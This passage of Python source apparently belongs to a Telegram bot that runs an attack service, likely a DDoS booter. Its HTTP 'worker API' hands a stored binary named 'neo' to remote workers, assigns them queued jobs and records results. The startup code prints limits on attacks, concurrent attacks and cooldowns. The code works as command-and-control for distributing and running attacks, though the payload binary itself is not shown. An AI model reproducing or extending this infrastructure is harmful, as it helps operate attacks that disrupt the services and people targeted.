            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **IMPORT COMPLETED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ Imported: {imported}\n"
                f"⏭️ Skipped: {skipped}",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "import_users", f"Imported {imported} users")
        except Exception as e:
            await update.message.reply_text(f"❌ **ERROR**\n{str(e)}")
    
    # Restore database
    elif step == "restore_database":
        await update.message.reply_text("♻️ **RESTORING DATABASE...**")
        
        try:
            file = await update.message.document.get_file()
            file_path = f"temp_restore_{user_id}.db"
            await file.download_to_drive(file_path)
            
            restore_database(file_path)
            
            os.remove(file_path)
            
            del temp_data[user_id]
            reply_markup = get_main_keyboard(user_id)
            
            await update.message.reply_text(
                f"✅ **DATABASE RESTORED**\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"Database has been restored from backup.",
                reply_markup=reply_markup
            )
            
            log_activity(user_id, "restore_database", "Restored database from backup")
        except Exception as e:
            await update.message.reply_text(f"❌ **ERROR**\n{str(e)}")

# ==================== MAIN FUNCTION ====================

def _start_health_server():
    """Worker API + health check. Railway PORT deta hai, wahi bind hota hai."""
    port = os.environ.get("PORT")
    if not port:
        return
    try:
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
        from urllib.parse import urlsplit, parse_qs

        class H(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def _send(self, obj, code=200):
                body = json.dumps(obj).encode()
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def _authed(self):
                return self.headers.get("X-Worker-Token", "") == WORKER_TOKEN

            def do_GET(self):
                u = urlsplit(self.path)
                q = parse_qs(u.query)
                p = u.path
                if p in ("/", "/health", "/healthz"):
                    return self._send({"ok": True, **runner_status()})
                if not self._authed():
                    return self._send({"ok": False, "error": "unauthorized"}, 401)

                name = (q.get("name") or ["worker"])[0][:64]
                host = (q.get("host") or [""])[0][:128]

                if p == "/api/ping":
                    worker_touch(name, host)
                    b = load_binary_file()
                    return self._send({
                        "ok": True,
                        "binary": bool(b),
                        "size": len(b) if b else 0,
                        "md5": hashlib.md5(b).hexdigest() if b else "",
                        "stop_id": get_setting("worker_stop_at", "0") or "0",
                        "pending": count_pending_jobs(),
                    })

                if p == "/api/binary":
                    b = load_binary_file()
                    if not b:
                        return self._send({"ok": False, "error": "no binary"}, 404)
                    self.send_response(200)
                    self.send_header("Content-Type", "application/octet-stream")
                    self.send_header("Content-Length", str(len(b)))
                    self.end_headers()
                    self.wfile.write(b)
                    return

                if p == "/api/job":
                    worker_touch(name, host)
                    job = claim_next_job(name)
                    return self._send({
                        "ok": True,
                        "job": job,
                        "stop_id": get_setting("worker_stop_at", "0") or "0",
                    })

                if p == "/api/status":
                    return self._send({"ok": True, **runner_status()})

                return self._send({"ok": False, "error": "not found"}, 404)

            def do_POST(self):
                u = urlsplit(self.path)
                if not self._authed():
                    return self._send({"ok": False, "error": "unauthorized"}, 401)
                if u.path != "/api/result":
                    return self._send({"ok": False, "error": "not found"}, 404)
                try:
                    n = int(self.headers.get("Content-Length", "0") or 0)
                    data = json.loads(self.rfile.read(n).decode() or "{}")
                except Exception:
                    data = {}
                job_id = str(data.get("job_id", ""))
                status = str(data.get("status", "done"))
                detail = str(data.get("detail", ""))
                ok = finish_job(job_id, status, detail)
                if ok:
                    try:
                        conn = _wdb()
                        conn.execute("UPDATE workers SET jobs_done = jobs_done + 1 WHERE name = ?",
                                     (str(data.get("worker", ""))[:64],))
                        conn.commit()
                        conn.close()
                    except Exception:
                        pass
                return self._send({"ok": ok})

            def log_message(self, *a):
                pass

        srv = ThreadingHTTPServer(("0.0.0.0", int(port)), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        print(f"🩺 api/health server on :{port}")
    except Exception as e:
        print(f"api server failed: {e}")


def main():
    """Main function"""
    # Initialize database
    init_database()
    init_worker_db()

    # Put neo back on disk if it is stored in the DB (after a restart)
    restore_binary_on_start()
    threading.Thread(target=_neo_reaper, daemon=True).start()
    _start_health_server()
    
    # Start scheduled tasks in background thread
    scheduler_thread = threading.Thread(target=run_scheduled_tasks, daemon=True)
    scheduler_thread.start()
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CallbackQueryHandler(button_callback))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_file))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_button_press))
    
    print("🤖 **BOT IS RUNNING...**")
    print("━━━━━━━━━━━━━━━━━━━━")
    print(f"📊 Database: {DB_PATH}")
    st = runner_status()
    print(f"🖥️ Mode: {st.get('mode')} | neo={'ready' if st['neo'] else 'MISSING'} | "
          f"workers_online={st.get('workers_online', 0)} | active={st['active']}")
    if not BOT_TOKEN:
        print("❌ BOT_TOKEN env var missing")
        return
    print(f"🔧 Maintenance: {get_setting('maintenance_mode', '0')}")
    print(f"⏱️ Cooldown: {get_setting('cooldown_duration', '40')}s")
    print(f"🎯 Max Attacks: {get_setting('max_attacks', '40')}")
    print(f"🚀 Max Concurrent: {get_setting('max_concurrent_attacks', '3')}")
    print("━━━━━━━━━━━━━━━━━━━━")
    
    # Run bot
    application.run_polling()

if __name__ == '__main__':
    main()
